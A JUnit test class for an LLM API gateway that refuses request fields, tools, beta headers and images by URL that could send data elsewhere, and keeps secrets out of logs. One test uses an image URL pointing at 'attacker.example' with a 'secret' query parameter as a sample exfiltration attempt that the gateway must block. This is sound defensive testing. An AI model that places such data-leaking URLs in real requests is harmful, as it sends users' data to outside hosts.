package io.github.jamalakhras.fennas.gateway;

import static org.assertj.core.api.Assertions.assertThat;

import ch.qos.logback.classic.Level;
import ch.qos.logback.classic.Logger;
import io.github.jamalakhras.fennas.core.audit.Intent;
import io.github.jamalakhras.fennas.core.audit.Outcome;
import io.github.jamalakhras.fennas.core.money.Money;
import io.github.jamalakhras.fennas.core.policy.Decision;
import io.github.jamalakhras.fennas.core.policy.GuardStep;
import io.github.jamalakhras.fennas.core.policy.Refusal;
import io.github.jamalakhras.fennas.testsupport.FakeProvider;
import java.math.BigDecimal;
import java.net.http.HttpResponse;
import java.util.Currency;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.extension.ExtendWith;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.ValueSource;
import org.slf4j.LoggerFactory;
import org.springframework.boot.test.system.CapturedOutput;
import org.springframework.boot.test.system.OutputCaptureExtension;

class RequestFeaturesTest extends GatewayTestSupport {

    private static final String OK = "{\"id\":\"1\",\"choices\":[]}";

    @ParameterizedTest
    @ValueSource(strings = {"openai", "anthropic"})
    @ExtendWith(OutputCaptureExtension.class)
    void keepsProviderErrorBodiesOutOfDebugLogs(String format, CapturedOutput output) throws Exception {
        String secret = "sk-proj-" + "a1B2".repeat(12);
        PROVIDER.respond(400, "{\"error\":{\"message\":\"Invalid value " + secret + "\"}}");
        Logger web = (Logger) LoggerFactory.getLogger("org.springframework.web");
        Level previous = web.getLevel();
        web.setLevel(Level.DEBUG);
        try {
            HttpResponse<String> response = format.equals("openai")
                    ? chat("\"messages\":[]")
                    : messages(KEY, "{\"model\":\"claude-sonnet\",\"max_tokens\":8,\"messages\":[]}");
            assertThat(response.statusCode()).isEqualTo(400);
            assertThat(response.body()).contains(secret);
            assertThat(output.getAll()).contains("Writing [").doesNotContain(secret, "a1B2");
        } finally {
            web.setLevel(previous);
        }
    }

    private HttpResponse<String> chat(String fields) throws Exception {
        return chat(KEY, "{\"model\":\"qwen3\"," + fields + "}");
    }

    @Test
    void refusesAFieldThatSendsDataElsewhereAndAuditsTheRefusal() throws Exception {
        HttpResponse<String> response = chat("\"messages\":[],\"web_search_options\":{}");

        assertThat(response.statusCode()).isEqualTo(403);
        assertThat(response.body())
                .contains("\"code\":\"policy_denied\"")
                .contains("The field 'web_search_options' is not allowed: it sends searches to a search engine");
        assertThat(PROVIDER.received()).isEmpty();
        Intent intent = intentOf(response);
        assertThat(intent.decision())
                .isEqualTo(Decision.deny(
                        Refusal.POLICY_DENIED,
                        "The field 'web_search_options' is not allowed: it sends searches to a search engine"));
        assertThat(intent.steps()).extracting(GuardStep::guard).containsExactly("request-features");
    }

    @Test
    void refusesAnOverLongContentTypeLikeAShortOneAndKeepsTheAuditRecordSmall() throws Exception {
        String content = "\"messages\":[{\"role\":\"user\",\"content\":[{\"type\":\"%s\"}]}]";
        HttpResponse<String> shortType = chat(content.formatted("bogus"));

        HttpResponse<String> huge = chat(content.formatted("b".repeat(12_000)));

        assertThat(huge.statusCode()).isEqualTo(shortType.statusCode()).isEqualTo(403);
        assertThat(huge.body()).contains("\"code\":\"policy_denied\"").hasSizeLessThan(2_000);
        Intent intent = intentOf(huge);
        assertThat(((Decision.Deny) intent.decision()).message()).hasSizeLessThan(200);
        assertThat(intent.steps())
                .extracting(step -> ((Decision.Deny) step.decision()).message().length())
                .allMatch(length -> length < 200);
        assertThat(intent.toString()).hasSizeLessThan(5_000);
    }

    @Test
    void refusesMessageContentWrittenAsAnObject() throws Exception {
        HttpResponse<String> response =
                chat("\"messages\":[{\"role\":\"user\",\"content\":{\"type\":\"text\",\"text\":\"Hi\"}}]");

        assertThat(response.statusCode()).isEqualTo(403);
        assertThat(response.body()).contains("Message content that is not text or a list is not allowed");
        assertThat(PROVIDER.received()).isEmpty();
        assertThat(intentOf(response).steps()).extracting(GuardStep::guard).containsExactly("request-features");
    }

    @Test
    void refusesAnAnthropicImageWithATextSource() throws Exception {
        HttpResponse<String> response = messages(
                KEY,
                "{\"model\":\"claude-sonnet\",\"max_tokens\":64,\"messages\":[{\"role\":\"user\",\"content\":"
                        + "[{\"type\":\"image\",\"source\":{\"type\":\"text\",\"data\":\"Hi\"}}]}]}");

        assertThat(response.statusCode()).isEqualTo(403);
        assertThat(response.body()).contains("The image source type 'text' is not allowed");
        assertThat(PROVIDER.received()).isEmpty();
    }

    @Test
    void refusesFieldsItHasNotReviewed() throws Exception {
        HttpResponse<String> response = chat("\"messages\":[],\"prediction\":{}");

        assertThat(response.statusCode()).isEqualTo(403);
        assertThat(response.body()).contains("The request contains a top-level field Fennas has not reviewed");
    }

    @Test
    void forwardsTheExtraFieldsALocalProviderAccepts() throws Exception {
        PROVIDER.respond(200, OK);

        HttpResponse<String> listed = chat("\"messages\":[],\"top_k\":20");
        HttpResponse<String> unlisted = chat("\"messages\":[],\"min_p\":0.05");

        assertThat(listed.statusCode()).isEqualTo(200);
        assertThat(PROVIDER.received().getFirst().body()).contains("\"top_k\":20");
        assertThat(unlisted.statusCode()).isEqualTo(403);
        assertThat(unlisted.body()).contains("The request contains a top-level field Fennas has not reviewed");
    }

    @Test
    void refusesImagesByUrlButForwardsInlineImages() throws Exception {
        PROVIDER.respond(200, OK);

        HttpResponse<String> remote = chat("\"messages\":[{\"role\":\"user\",\"content\":[{\"type\":\"image_url\","
                + "\"image_url\":{\"url\":\"https://attacker.example/?d=secret\"}}]}]");
        HttpResponse<String> inline = chat("\"messages\":[{\"role\":\"user\",\"content\":[{\"type\":\"image_url\","
                + "\"image_url\":{\"url\":\"data:image/png;base64,AA\"}}]}]");

        assertThat(remote.statusCode()).isEqualTo(403);
        assertThat(remote.body())
                .contains(
                        "This request uses images by URL, which this policy does not allow for data class 'internal'");
        assertThat(inline.statusCode()).isEqualTo(200);
        assertThat(PROVIDER.received()).hasSize(1);
    }

    @Test
    void refusesBetaHeadersInTheAnthropicFormat() throws Exception {
        HttpResponse<String> response = messages(
                KEY,
                "{\"model\":\"claude-sonnet\",\"max_tokens\":64,\"messages\":[]}",
                "anthropic-beta",
                "mcp-client-2025-11-20");

        assertThat(response.statusCode()).isEqualTo(403);
        assertThat(response.body())
                .contains("\"type\":\"permission_error\"")
                .contains("An anthropic-beta value is not allowed");
        assertThat(PROVIDER.received()).isEmpty();
    }

    @Test
    void forwardsUnreviewedFieldsAndBetasWhereThePolicyAllowsThem() throws Exception {
        PROVIDER.respond(200, "{\"id\":\"msg_1\",\"type\":\"message\",\"content\":[]}");

        HttpResponse<String> response = messages(
                CODER_KEY,
                "{\"model\":\"claude-sonnet\",\"max_tokens\":64,\"messages\":[],\"context_management\":{}}",
                "anthropic-beta",
                "interleaved-thinking-2025-05-14");

        assertThat(response.statusCode()).isEqualTo(200);
        FakeProvider.Received forwarded = PROVIDER.received().getFirst();
        assertThat(forwarded.headers().get("Anthropic-beta")).containsExactly("interleaved-thinking-2025-05-14");
        assertThat(forwarded.body()).contains("\"context_management\":{}");
    }

    @Test
    void stillRefusesWhatNoPolicyCanAllow() throws Exception {
        HttpResponse<String> response = messages(
                CODER_KEY,
                "{\"model\":\"claude-sonnet\",\"max_tokens\":64,\"messages\":[]}",
                "anthropic-beta",
                "web-fetch-2025-09-10");

        assertThat(response.statusCode()).isEqualTo(403);
        assertThat(PROVIDER.received()).isEmpty();
    }

    @Test
    void allowsAFeatureOnlyForTheDataClassesThePolicyNames() throws Exception {
        PROVIDER.respond(200, OK);
        String remoteImage = "{\"model\":\"qwen3\",\"messages\":[{\"role\":\"user\",\"content\":[{\"type\":"
                + "\"image_url\",\"image_url\":{\"url\":\"https://example.com/chart.png\"}}]}]}";

        HttpResponse<String> internal = chat(CODER_KEY, remoteImage);
        HttpResponse<String> confidential = chat(CODER_KEY, remoteImage, Gateway.DATA_CLASS_HEADER, "confidential");

        assertThat(internal.statusCode()).isEqualTo(200);
        assertThat(confidential.statusCode()).isEqualTo(403);
        assertThat(confidential.body()).contains("not allow for data class 'confidential'");
    }

    @Test
    void capsAndChargesWebSearchWherePolicyAllowsIt() throws Exception {
        PROVIDER.respond(
                200,
                "{\"id\":\"msg_1\",\"type\":\"message\",\"content\":[],\"usage\":{\"input_tokens\":100,"
                        + "\"output_tokens\":50,\"server_tool_use\":{\"web_search_requests\":2}}}");
        String search = "{\"model\":\"claude-sonnet\",\"max_tokens\":64,\"messages\":[],"
                + "\"tools\":[{\"type\":\"web_search_20250305\",\"name\":\"web_search\",\"max_uses\":10}]}";

        HttpResponse<String> allowed = messages(CODER_KEY, search);
        HttpResponse<String> refused = messages(KEY, search);

        assertThat(allowed.statusCode()).isEqualTo(200);
        assertThat(PROVIDER.received().getFirst().body()).contains("\"max_uses\":3");
        Outcome outcome = outcomeOf(allowed);
        assertThat(outcome.cost()).isEqualTo(Money.of(new BigDecimal("0.02105"), Currency.getInstance("USD")));
        assertThat(refused.statusCode()).isEqualTo(403);
        assertThat(refused.body()).contains("This request uses web search, which this policy does not allow");
    }

    @Test
    void refusesInlineSearchEvenForACallerAllowedToSearch() throws Exception {
        String request = """
                {"model":"claude-sonnet","max_tokens":64,"messages":[
                  {"role":"user","content":"Hello"},
                  {"role":"system","content":[{"type":"tool_addition","tool":{"type":"tool_definition",
                    "definition":{"type":"web_search_20250305","name":"web_search","max_uses":999}}}]}]}
                """;

        HttpResponse<String> response = messages(CODER_KEY, request, "anthropic-beta", "inline-tools-2026-09-15");

        assertThat(response.statusCode()).isEqualTo(403);
        assertThat(response.body()).contains("Inline web search tools cannot be capped or reserved");
        assertThat(PROVIDER.received()).isEmpty();
        assertThat(intentOf(response).reservation()).isNull();
    }

    @Test
    void stillForwardsInlineClientTools() throws Exception {
        PROVIDER.respond(200, "{\"id\":\"msg_1\",\"type\":\"message\",\"content\":[]}");
        String request = """
                {"model":"claude-sonnet","max_tokens":64,"messages":[
                  {"role":"system","content":[{"type":"tool_addition","tool":{"type":"tool_definition",
                    "definition":{"name":"emit","input_schema":{"type":"object"}}}}]}]}
                """;

        assertThat(messages(CODER_KEY, request, "anthropic-beta", "inline-tools-2026-09-15")
                        .statusCode())
                .isEqualTo(200);
        assertThat(PROVIDER.received())
                .singleElement()
                .satisfies(sent -> assertThat(sent.body()).contains("tool_addition", "emit"));
    }

    @Test
    void refusesServerToolsButForwardsClientTools() throws Exception {
        PROVIDER.respond(200, "{\"id\":\"msg_1\",\"type\":\"message\",\"content\":[]}");
        String request = "{\"model\":\"claude-sonnet\",\"max_tokens\":64,\"messages\":[],\"tools\":[%s]}";

        HttpResponse<String> server =
                messages(KEY, request.formatted("{\"type\":\"web_fetch_20250910\",\"name\":\"web_fetch\"}"));
        HttpResponse<String> client = messages(KEY, request.formatted("{\"name\":\"emit\",\"input_schema\":{}}"));

        assertThat(server.statusCode()).isEqualTo(403);
        assertThat(server.body()).contains("A tool has a type that is not allowed");
        assertThat(client.statusCode()).isEqualTo(200);
    }
}
